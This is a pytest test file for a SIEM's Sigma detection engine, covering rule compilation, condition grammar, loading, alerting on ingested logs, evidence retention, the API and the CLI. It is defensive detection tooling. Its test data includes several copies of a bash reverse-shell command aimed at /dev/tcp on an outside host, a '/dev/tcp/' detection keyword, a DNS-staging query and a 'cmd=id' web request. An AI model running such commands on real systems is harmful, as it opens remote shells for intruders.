"""Sigma rule support: compiler, loader, detection, evidence, API and CLI."""

from __future__ import annotations

import json
import sqlite3
import textwrap
from datetime import datetime, timedelta, timezone
from pathlib import Path

import pytest

from backend.app import notify, rules, siem, sigma
from backend.app.migration_state import ensure_database_file_exists
from backend.app.migrations.runner import migrate

REPO_ROOT = Path(__file__).resolve().parents[2]


# --------------------------------------------------------------------------- #
# Helpers
# --------------------------------------------------------------------------- #


def _rule(yaml_text: str, name: str = "test_rule.yml") -> sigma.SigmaRule:
    import yaml

    return sigma.compile_rule(yaml.safe_load(textwrap.dedent(yaml_text)), Path(name))


def _linux(detection: str, **extra: str) -> str:
    header = "\n".join(f"{k}: {v}" for k, v in extra.items())
    return f"""
title: Test
{header}
logsource:
    product: linux
detection:
{textwrap.indent(textwrap.dedent(detection), '    ')}
"""


def _event(**fields) -> sigma.EventView:
    base = {
        "timestamp": "2026-12-11T10:00:00+00:00",
        "host": "web-01",
        "event_type": "linux_log",
        "username": None,
        "source_ip": None,
        "severity": "info",
        "raw_message": "",
    }
    base.update(fields)
    return sigma.EventView(base)


def _matches(rule_yaml: str, **fields) -> bool:
    return _rule(rule_yaml).matches(_event(**fields))


def _now(offset_seconds: int = 0) -> str:
    return (datetime.now(timezone.utc) + timedelta(seconds=offset_seconds)).isoformat(timespec="seconds")


@pytest.fixture
def db(tmp_path, monkeypatch):
    path = tmp_path / "sigma.db"
    monkeypatch.setenv("GREYWATCH_DB", str(path))
    monkeypatch.setenv("GREYWATCH_REQUIRE_BACKUP", "0")
    monkeypatch.setenv("GREYWATCH_NOTIFY_WORKER", "0")
    ensure_database_file_exists(path)
    migrate(str(path))
    return path


@pytest.fixture
def rule_dir(tmp_path, monkeypatch):
    """An empty, active Sigma rules directory; write files then call load()."""
    directory = tmp_path / "rules"
    directory.mkdir()
    monkeypatch.setenv("GREYWATCH_SIGMA_ENABLED", "1")
    monkeypatch.setenv("GREYWATCH_SIGMA_RULES_DIR", str(directory))

    class RuleDir:
        path = directory

        def write(self, name: str, text: str) -> Path:
            target = directory / name
            target.write_text(textwrap.dedent(text), encoding="utf-8")
            return target

        def load(self) -> sigma.LoadResult:
            return sigma.reload()

    return RuleDir()


def _rows(path, sql, params=()):
    connection = sqlite3.connect(path)
    connection.row_factory = sqlite3.Row
    try:
        return [dict(r) for r in connection.execute(sql, params).fetchall()]
    finally:
        connection.close()


def _failed(ip: str, user: str, index: int = 0) -> str:
    stamp = datetime.now().strftime("%b %d %H:%M:%S")
    return f"{stamp} web-01 sshd[{4100 + index}]: Failed password for {user} from {ip} port {50000 + index} ssh2"


SPRAY_RULE = """
title: Spray
level: high
tags: [attack.t1110.003]
logsource:
    product: linux
    service: sshd
detection:
    selection:
        event_type: [ssh_login_failed, ssh_invalid_user]
    timeframe: 10m
    condition: selection | count(username) by source_ip >= 5
"""

REVSHELL_RULE = """
title: Reverse shell
level: high
tags: [attack.t1059.004]
logsource:
    product: linux
detection:
    keywords:
        - '/dev/tcp/'
    condition: keywords
"""


# --------------------------------------------------------------------------- #
# Value matching (Sigma specification semantics)
# --------------------------------------------------------------------------- #


def test_plain_string_is_exact_and_case_insensitive():
    rule = _linux("selection:\n    username: Root\ncondition: selection")
    assert _matches(rule, username="root")
    assert not _matches(rule, username="rooted")


def test_wildcards_and_escaped_wildcards():
    rule = _linux("selection:\n    username: 'adm?n*'\ncondition: selection")
    assert _matches(rule, username="admin01")
    assert not _matches(rule, username="xadmin")
    literal = _linux("selection:\n    raw_message|contains: 'a\\*b'\ncondition: selection")
    assert _matches(literal, raw_message="x a*b y")
    assert not _matches(literal, raw_message="x aXb y")


@pytest.mark.parametrize(
    "modifier, value, actual, expected",
    [
        ("contains", "shadow", "cat /etc/SHADOW", True),
        ("startswith", "/usr", "/usr/bin/id", True),
        ("startswith", "/usr", "x/usr", False),
        ("endswith", ".sh", "run.sh", True),
        ("endswith", ".sh", "run.sh.bak", False),
    ],
)
def test_contains_startswith_endswith(modifier, value, actual, expected):
    rule = _linux(f"selection:\n    raw_message|{modifier}: '{value}'\ncondition: selection")
    assert _matches(rule, raw_message=actual) is expected


def test_value_list_is_or_and_all_modifier_is_and():
    any_rule = _linux("selection:\n    raw_message|contains: [alpha, beta]\ncondition: selection")
    all_rule = _linux("selection:\n    raw_message|contains|all: [alpha, beta]\ncondition: selection")
    assert _matches(any_rule, raw_message="only beta")
    assert not _matches(all_rule, raw_message="only beta")
    assert _matches(all_rule, raw_message="beta then alpha")


def test_regex_cased_and_flags():
    case_sensitive = _linux("selection:\n    raw_message|re: 'COMMAND=/bin/(ba)?sh$'\ncondition: selection")
    insensitive = _linux("selection:\n    raw_message|re|i: 'command=/bin/sh$'\ncondition: selection")
    assert _matches(case_sensitive, raw_message="USER=root ; COMMAND=/bin/bash")
    assert not _matches(case_sensitive, raw_message="command=/bin/bash")
    assert _matches(insensitive, raw_message="COMMAND=/bin/sh")
    cased = _linux("selection:\n    username|cased: Admin\ncondition: selection")
    assert not _matches(cased, username="admin")


def test_wildcard_matcher_agrees_with_a_regex_reference():
    """The linear matcher must give exactly the regex answer (Sigma semantics)."""
    import random
    import re

    def reference(pattern, text, start, end, cased):
        out, i = [], 0
        while i < len(pattern):
            ch = pattern[i]
            if ch == "\\" and i + 1 < len(pattern) and pattern[i + 1] in "*?\\":
                out.append(re.escape(pattern[i + 1]))
                i += 2
                continue
            out.append(".*" if ch == "*" else "." if ch == "?" else re.escape(ch))
            i += 1
        regex = ("^" if start else "") + "".join(out) + ("$" if end else "")
        return re.search(regex, text, re.DOTALL | (0 if cased else re.I)) is not None

    rng = random.Random(1337)
    for _ in range(20000):
        pattern = "".join(rng.choice("abA**?\\") for _ in range(rng.randint(0, 7)))
        text = "".join(rng.choice("abAB*?\\") for _ in range(rng.randint(0, 9)))
        start, end, cased = rng.random() < 0.5, rng.random() < 0.5, rng.random() < 0.3
        matcher = sigma._Wildcard(pattern, anchor_start=start, anchor_end=end, cased=cased)
        assert matcher(text) == reference(pattern, text, start, end, cased), (pattern, text, start, end, cased)


def test_hostile_input_cannot_cause_backtracking():
    import time

    rule = _linux("s:\n    raw_message: '*a*b*c*d*e*'\ncondition: s")
    started = time.perf_counter()
    assert not _matches(rule, raw_message="a" * 1_000_000)
    assert time.perf_counter() - started < 0.5


def test_cidr_numeric_comparisons_exists_and_null():
    cidr = _linux("selection:\n    source_ip|cidr: 10.0.0.0/8\ncondition: selection")
    assert _matches(cidr, source_ip="10.20.30.40")
    assert not _matches(cidr, source_ip="11.0.0.1")
    assert not _matches(cidr, source_ip="not-an-ip")
    gte = _linux("selection:\n    dest_port|gte: 1024\ncondition: selection")
    assert _matches(gte, dest_port=4444) and not _matches(gte, dest_port=22)
    exists = _linux("selection:\n    username|exists: true\ncondition: selection")
    assert _matches(exists, username="x") and not _matches(exists, username=None)
    null = _linux("selection:\n    username: null\ncondition: selection")
    assert _matches(null, username=None) and not _matches(null, username="x")


def test_numbers_match_numerically_or_textually():
    rule = _linux("selection:\n    dest_port: 4444\ncondition: selection")
    assert _matches(rule, dest_port=4444)
    assert _matches(rule, dest_port="4444")
    assert not _matches(rule, dest_port=44444)


def test_keyword_lists_search_the_raw_message():
    rule = _linux("keywords:\n    - 'new user'\n    - 'UID=0,'\ncondition: keywords")
    assert _matches(rule, raw_message="useradd[1]: new user: name=x, UID=1000,")
    assert not _matches(rule, raw_message="session opened")


def test_list_of_maps_is_or_of_and_maps():
    rule = _linux(
        "selection:\n    - username: root\n      host: web-01\n    - username: admin\ncondition: selection"
    )
    assert _matches(rule, username="root", host="web-01")
    assert not _matches(rule, username="root", host="db-01")
    assert _matches(rule, username="admin", host="db-01")


def test_field_aliases_resolve_to_greywatch_fields():
    rule = _linux("selection:\n    User: root\n    SourceIp|cidr: 203.0.113.0/24\ncondition: selection")
    assert _matches(rule, username="root", source_ip="203.0.113.9")


def test_program_is_derived_from_the_syslog_tag():
    rule = _linux("selection:\n    program: useradd\ncondition: selection")
    assert _matches(rule, raw_message="Dec 11 10:00:00 web-01 useradd[1337]: new user")
    assert not _matches(rule, raw_message="Dec 11 10:00:00 web-01 cron[1]: run")


# --------------------------------------------------------------------------- #
# Conditions
# --------------------------------------------------------------------------- #


def _cond(condition: str) -> str:
    return _linux(
        f"""
        sel_a:
            raw_message|contains: alpha
        sel_b:
            raw_message|contains: beta
        _filter:
            raw_message|contains: noise
        condition: {condition}
        """
    )


@pytest.mark.parametrize(
    "condition, message, expected",
    [
        ("sel_a and not _filter", "alpha", True),
        ("sel_a and not _filter", "alpha noise", False),
        ("sel_a or sel_b and _filter", "alpha", True),  # and binds tighter
        ("(sel_a or sel_b) and _filter", "alpha", False),
        ("1 of sel_*", "beta", True),
        ("all of sel_*", "beta", False),
        ("all of sel_*", "alpha beta", True),
        ("1 of them", "noise", False),  # 'them' excludes _-prefixed searches
        ("not 1 of sel_*", "gamma", True),
    ],
)
def test_condition_grammar(condition, message, expected):
    assert _matches(_cond(condition), raw_message=message) is expected


def test_condition_list_is_or():
    rule = _linux(
        "a:\n    raw_message|contains: x\nb:\n    raw_message|contains: y\ncondition:\n    - a\n    - b"
    )
    assert _matches(rule, raw_message="y")


@pytest.mark.parametrize(
    "condition, message",
    [
        ("missing", "unknown search"),
        ("sel_a and", "ends unexpectedly"),
        ("(sel_a", r"missing '\)'"),
        ("1 of nothing_*", "matches no search"),
        ("sel_a | near sel_b", "'near'"),
        ("sel_a | sum(x) > 3", "only count"),
    ],
)
def test_invalid_conditions_are_rejected(condition, message):
    with pytest.raises(sigma.SigmaError, match=message):
        _rule(_cond(condition))


def test_aggregation_is_parsed():
    rule = _rule(SPRAY_RULE)
    assert rule.aggregation.describe() == "count(username) by source_ip >= 5"
    assert rule.timeframe == timedelta(minutes=10)
    assert rule.attack_ids == ("T1110.003",)


# --------------------------------------------------------------------------- #
# Logsource and fields
# --------------------------------------------------------------------------- #


@pytest.mark.parametrize(
    "logsource, reason",
    [
        ("product: windows\n    service: security", "product 'windows'"),
        ("product: linux\n    category: process_creation", "category 'process_creation'"),
        ("product: linux\n    service: auditd", "auditd"),
        ("product: zeek\n    service: dns", "product 'zeek'"),
    ],
)
def test_uncollected_telemetry_is_skipped_with_a_reason(logsource, reason):
    text = f"title: x\nlogsource:\n    {logsource}\ndetection:\n    s:\n        a: b\n    condition: s\n"
    with pytest.raises(sigma.SigmaError, match=reason):
        _rule(text)


def test_unknown_field_is_skipped_not_half_applied():
    with pytest.raises(sigma.SigmaError, match="field 'CommandLine'"):
        _rule(_linux("s:\n    CommandLine|contains: x\ncondition: s"))
    with pytest.raises(sigma.SigmaError, match="field 'cs-username'"):
        _rule(
            "title: x\nlogsource:\n    category: webserver\ndetection:\n"
            "    s:\n        cs-username: bob\n    condition: s\n"
        )


def test_sshd_service_covers_parsed_and_raw_sshd_events():
    rule = _rule(
        "title: x\nlogsource:\n    product: linux\n    service: sshd\ndetection:\n"
        "    s:\n        raw_message|contains: from\n    condition: s\n"
    )
    assert rule.matches(_event(event_type="ssh_login_failed", raw_message="Failed password for x from 1.2.3.4"))
    assert rule.matches(_event(raw_message="Dec 11 10:00:00 h sshd[1]: error from 1.2.3.4"))
    assert not rule.matches(_event(raw_message="Dec 11 10:00:00 h cron[1]: run from cron"))
    assert not rule.matches(_event(event_type="suricata_flow", raw_message="from"))


def test_network_rules_read_suricata_eve_fields():
    eve = {
        "event_type": "dns",
        "src_ip": "10.0.0.5",
        "dns": {"queries": [{"rrname": "aaa.stage.123456.evil.test", "rrtype": "A"}]},
    }
    rule = _rule(
        "title: x\nlogsource:\n    category: dns\ndetection:\n"
        "    s:\n        query|contains: '.stage.123456.'\n    condition: s\n"
    )
    view = _event(event_type="suricata_dns", source_ip="10.0.0.5", raw_message=json.dumps(eve))
    assert rule.matches(view)
    assert not rule.matches(_event(event_type="suricata_http", raw_message=json.dumps(eve)))


def test_web_rules_use_derived_url_parts():
    eve = {"event_type": "http", "http": {"url": "/cgi-bin/admin.php?cmd=id", "hostname": "x"}}
    stem = _rule(
        "title: x\nlogsource:\n    category: webserver\ndetection:\n"
        "    s:\n        cs-uri-stem|endswith: '.php'\n        cs-uri-query|contains: 'cmd='\n    condition: s\n"
    )
    assert stem.matches(_event(event_type="suricata_http", raw_message=json.dumps(eve)))


# --------------------------------------------------------------------------- #
# Loading
# --------------------------------------------------------------------------- #


def test_loader_reports_every_file(tmp_path):
    (tmp_path / "good.yml").write_text(REVSHELL_RULE)
    (tmp_path / "deprecated.yml").write_text(REVSHELL_RULE + "status: deprecated\n")
    (tmp_path / "broken.yml").write_text("title: [unterminated\n")
    (tmp_path / "multi.yml").write_text(REVSHELL_RULE + "\n---\n" + REVSHELL_RULE)
    (tmp_path / "windows.yaml").write_text(
        "title: w\nlogsource:\n    product: windows\ndetection:\n    s:\n        a: b\n    condition: s\n"
    )
    (tmp_path / "notes.txt").write_text("ignored: not yaml")
    result = sigma.load_rules([tmp_path])
    assert [r.rule_id for r in result.rules] == ["SIGMA_GOOD"]
    reasons = {Path(s["file"]).name: s["reason"] for s in result.skipped}
    assert set(reasons) == {"deprecated.yml", "broken.yml", "multi.yml", "windows.yaml"}
    assert "deprecated" in reasons["deprecated.yml"]
    assert reasons["broken.yml"].startswith("unreadable")


def test_long_file_names_get_unique_stable_ids():
    a = sigma.rule_id_for(Path("web_exploit_cve_2023_4966_citrix_sensitive_information_disclosure_exploit.yml"))
    b = sigma.rule_id_for(Path("web_exploit_cve_2023_4966_citrix_sensitive_information_disclosure_exploit_attempt.yml"))
    assert a != b and len(a) <= 64 and len(b) <= 64
    assert a == sigma.rule_id_for(Path("web_exploit_cve_2023_4966_citrix_sensitive_information_disclosure_exploit.yml"))


def test_every_bundled_rule_loads():
    """Regression guard for rules/sigma: nothing in the shipped pack is skipped."""
    result = sigma.load_rules([REPO_ROOT / "rules" / "sigma"])
    assert result.skipped == []
    assert len(result.rules) >= 140
    assert {r.rule_id for r in result.rules} >= {
        "SIGMA_GW_SSH_PASSWORD_SPRAYING",
        "SIGMA_GW_SSH_ROOT_LOGIN",
        "SIGMA_LNX_PRIVILEGED_USER_CREATION",
    }


def test_disabled_flag_loads_nothing(monkeypatch):
    monkeypatch.setenv("GREYWATCH_SIGMA_ENABLED", "0")
    result = sigma.reload()
    assert result.enabled is False and result.rules == []


# --------------------------------------------------------------------------- #
# Detection through the real ingest path
# --------------------------------------------------------------------------- #


def test_rule_fires_on_ingest_and_links_exact_evidence(db, rule_dir):
    rule_dir.write("root_login.yml", """
        title: Root login
        level: high
        logsource:
            product: linux
            service: sshd
        detection:
            s:
                event_type: ssh_login_failed
                username: root
            condition: s
    """)
    rule_dir.load()
    result = siem.ingest_lines([_failed("198.51.100.1", "root", 1), _failed("198.51.100.1", "admin", 2)])
    sigma_alerts = [a for a in result["alerts"] if a["rule_id"] == "SIGMA_ROOT_LOGIN"]
    assert len(sigma_alerts) == 1
    alert = sigma_alerts[0]
    assert alert["severity"] == "high" and alert["source_ip"] == "198.51.100.1"

    detail = siem.get_alert_detail(alert["id"])
    assert [e["username"] for e in detail["evidence_events"]] == ["root"]

    # A second match from the same source aggregates into the open alert.
    again = siem.ingest_lines([_failed("198.51.100.1", "root", 3)])
    assert not [a for a in again["alerts"] if a["rule_id"] == "SIGMA_ROOT_LOGIN"]
    detail = siem.get_alert_detail(alert["id"])
    assert len(detail["evidence_events"]) == 2
    assert detail["alert"]["event_count"] == 2


def test_aggregation_counts_across_batches(db, rule_dir):
    rule_dir.write("spray.yml", SPRAY_RULE)
    rule_dir.load()
    ip = "203.0.113.50"
    first = siem.ingest_lines([_failed(ip, u, i) for i, u in enumerate(["a", "b", "c"])])
    assert not [a for a in first["alerts"] if a["rule_id"].startswith("SIGMA_")]
    # Same user again does not add a distinct username.
    second = siem.ingest_lines([_failed(ip, "a", 9)])
    assert not [a for a in second["alerts"] if a["rule_id"].startswith("SIGMA_")]
    third = siem.ingest_lines([_failed(ip, u, 10 + i) for i, u in enumerate(["d", "e"])])
    fired = [a for a in third["alerts"] if a["rule_id"] == "SIGMA_SPRAY"]
    assert len(fired) == 1
    evidence = siem.get_alert_detail(fired[0]["id"])["evidence_events"]
    assert len(evidence) == 6  # every match in the window, including the repeat
    assert "5 distinct username" in fired[0]["description"]


def test_other_sources_are_counted_separately(db, rule_dir):
    rule_dir.write("spray.yml", SPRAY_RULE)
    rule_dir.load()
    lines = [_failed("192.0.2.1", u, i) for i, u in enumerate("abc")]
    lines += [_failed("192.0.2.2", u, 10 + i) for i, u in enumerate("de")]
    result = siem.ingest_lines(lines)
    assert not [a for a in result["alerts"] if a["rule_id"].startswith("SIGMA_")]


def test_matching_raw_lines_are_stored_and_others_are_not(db, rule_dir):
    rule_dir.write("revshell.yml", REVSHELL_RULE)
    rule_dir.load()
    result = siem.ingest_lines([
        "Dec 11 10:14:02 web-01 bash[2201]: bash -i >& /dev/tcp/198.51.100.66/4444 0>&1",
        "Dec 11 10:16:00 web-01 CRON[999]: (root) CMD (run-parts /etc/cron.hourly)",
    ])
    events = _rows(db, "SELECT event_type, host, raw_message FROM events")
    assert len(events) == 1
    assert events[0]["event_type"] == "linux_log" and events[0]["host"] == "web-01"
    assert [a["rule_id"] for a in result["alerts"]] == ["SIGMA_REVSHELL"]
    assert result["alerts"][0]["category"] == "host=web-01"


def test_raw_lines_are_dropped_when_no_rule_wants_them(db, rule_dir):
    rule_dir.write("spray.yml", SPRAY_RULE)  # sshd-only, but still accepts raw sshd lines
    rule_dir.load()
    siem.ingest_lines(["Dec 11 10:14:02 web-01 bash[2201]: bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"])
    assert _rows(db, "SELECT * FROM events") == []


def test_journal_records_are_matched_with_their_identifier():
    event = sigma.EventView(
        {"event_type": "linux_log", "raw_message": "useradd[42]: new user: name=x, UID=0, GID=0,"}
    )
    assert event.program == "useradd"


def test_journal_unparsed_record_builds_a_tagged_event(rule_dir):
    rule_dir.write("revshell.yml", REVSHELL_RULE)
    rule_dir.load()
    record = {
        "MESSAGE": "bash -i >& /dev/tcp/198.51.100.66/4444 0>&1",
        "SYSLOG_IDENTIFIER": "bash",
        "_PID": "2201",
        "_HOSTNAME": "web-01",
        "__CURSOR": "s=abc",
    }
    event = sigma.match_unparsed_journal(record, "2026-12-11T10:00:00+00:00")
    assert event["raw_message"].startswith("bash[2201]: ")
    assert event["source"] == "journal" and event["source_record_id"] == "s=abc"
    assert sigma.match_unparsed_journal({**record, "MESSAGE": "harmless"}, "2026-12-11T10:00:00+00:00") is None


def test_open_sigma_alert_evidence_is_protected_from_retention(db, rule_dir):
    rule_dir.write("revshell.yml", REVSHELL_RULE)
    rule_dir.load()
    siem.ingest_lines(["Dec 11 10:14:02 web-01 bash[1]: bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"])
    event_id = _rows(db, "SELECT id FROM events")[0]["id"]
    with siem._connection() as connection:
        assert event_id in siem._protected_event_ids(connection)


def test_evidence_survives_rule_removal(db, rule_dir):
    path = rule_dir.write("revshell.yml", REVSHELL_RULE)
    rule_dir.load()
    result = siem.ingest_lines(["Dec 11 10:14:02 web-01 bash[1]: bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"])
    alert_id = result["alerts"][0]["id"]
    path.unlink()
    assert rule_dir.load().rules == []
    detail = siem.get_alert_detail(alert_id)
    assert len(detail["evidence_events"]) == 1


def test_a_failing_rule_does_not_break_ingestion(db, rule_dir, monkeypatch):
    rule_dir.write("revshell.yml", REVSHELL_RULE)
    result = rule_dir.load()

    def _boom(view):
        raise RuntimeError("bad rule")

    monkeypatch.setattr(result.rules[0], "matcher", _boom)
    out = siem.ingest_lines([_failed("198.51.100.9", "x", 1)])
    assert len(out["events"]) == 1


def test_sigma_alerts_are_queued_for_notification(db, rule_dir):
    rule_dir.write("revshell.yml", REVSHELL_RULE)
    rule_dir.load()
    notify.create_target(
        {"name": "hook", "type": "webhook", "webhook": {"url": "https://example.com/h"},
         "rule_ids": ["SIGMA_REVSHELL"]}
    )
    siem.ingest_lines(["Dec 11 10:14:02 web-01 bash[1]: bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"])
    assert len(_rows(db, "SELECT * FROM notification_outbox")) == 1


def test_matches_outside_the_window_are_pruned(db, rule_dir):
    rule_dir.write("spray.yml", SPRAY_RULE)
    rule_dir.load()
    old = (datetime.now(timezone.utc) - timedelta(hours=2)).isoformat(timespec="seconds")
    siem.ingest_lines([f"{old} web-01 sshd[1]: Failed password for a from 192.0.2.9 port 1 ssh2"])
    assert len(_rows(db, "SELECT * FROM sigma_matches")) == 1
    siem.ingest_lines([_failed("192.0.2.9", "b", 2)])
    remaining = _rows(db, "SELECT matched_at FROM sigma_matches")
    assert len(remaining) == 1 and remaining[0]["matched_at"] > old


# --------------------------------------------------------------------------- #
# Registry, API and CLI
# --------------------------------------------------------------------------- #


def test_reload_replaces_registered_rules(rule_dir):
    rule_dir.write("one.yml", REVSHELL_RULE)
    rule_dir.load()
    assert rules.get_rule("SIGMA_ONE").title == "Reverse shell"
    (rule_dir.path / "one.yml").unlink()
    rule_dir.write("two.yml", REVSHELL_RULE)
    rule_dir.load()
    assert "SIGMA_ONE" not in {r.id for r in rules.all_rules()}
    assert rules.get_rule("SIGMA_TWO") is not None


def test_rules_api_lists_builtin_sigma_and_skipped(db, rule_dir, monkeypatch):
    from fastapi.testclient import TestClient
    from backend.app.main import app

    rule_dir.write("revshell.yml", REVSHELL_RULE)
    rule_dir.write("auditd.yml", REVSHELL_RULE.replace("product: linux", "product: linux\n    service: auditd"))
    monkeypatch.setenv("GREYWATCH_API_TOKEN", "rules-token")
    headers = {"Authorization": "Bearer rules-token"}
    with TestClient(app) as client:
        body = client.get("/api/v1/rules", headers=headers).json()
        assert {r["id"] for r in body["builtin"]} >= {"SSH_BRUTE_FORCE", "PORT_SCAN"}
        assert [r["id"] for r in body["sigma"]] == ["SIGMA_REVSHELL"]
        assert body["sigma"][0]["attack_ids"] == ["T1059.004"]
        assert not body["sigma"][0]["file"].startswith("/")
        assert body["sigma_status"]["skipped"][0]["reason"].endswith("auditd records are not collected")

        rule_dir.write("second.yml", REVSHELL_RULE)
        reloaded = client.post("/api/v1/rules/reload", headers=headers).json()
        assert {r["id"] for r in reloaded["sigma"]} == {"SIGMA_REVSHELL", "SIGMA_SECOND"}
        audit = _rows(db, "SELECT event_type FROM audit_log WHERE event_type = 'sigma_rules_reloaded'")
        assert len(audit) == 1

        assert client.get("/api/v1/rules").status_code == 401


def test_cli_validate_and_test(tmp_path, capsys):
    (tmp_path / "spray.yml").write_text(SPRAY_RULE)
    (tmp_path / "bad.yml").write_text("title: x\nlogsource:\n    product: windows\ndetection: {}\n")
    assert sigma.main(["validate", str(tmp_path)]) == 0
    assert sigma.main(["validate", "--strict", str(tmp_path)]) == 1
    out = capsys.readouterr().out
    assert "loaded   SIGMA_SPRAY" in out and "skipped" in out

    log = tmp_path / "auth.log"
    log.write_text((REPO_ROOT / "sample-logs" / "ssh-auth.log").read_text())
    (tmp_path / "bad.yml").unlink()
    assert sigma.main(["test", str(tmp_path / "spray.yml"), str(log)]) == 0
    out = capsys.readouterr().out
    assert "ALERT SIGMA_SPRAY  source_ip=203.0.113.10" in out


def test_bundled_pack_catches_the_sample_attack(db, monkeypatch):
    """End to end with the shipped rules: the sample log is a password spray."""
    monkeypatch.setenv("GREYWATCH_SIGMA_ENABLED", "1")
    monkeypatch.delenv("GREYWATCH_SIGMA_RULES_DIR", raising=False)
    sigma.reload()
    lines = (REPO_ROOT / "sample-logs" / "ssh-auth.log").read_text().splitlines()
    result = siem.ingest_lines(lines)
    assert {a["rule_id"] for a in result["alerts"]} == {
        "SSH_BRUTE_FORCE",
        "SIGMA_GW_SSH_PASSWORD_SPRAYING",
    }
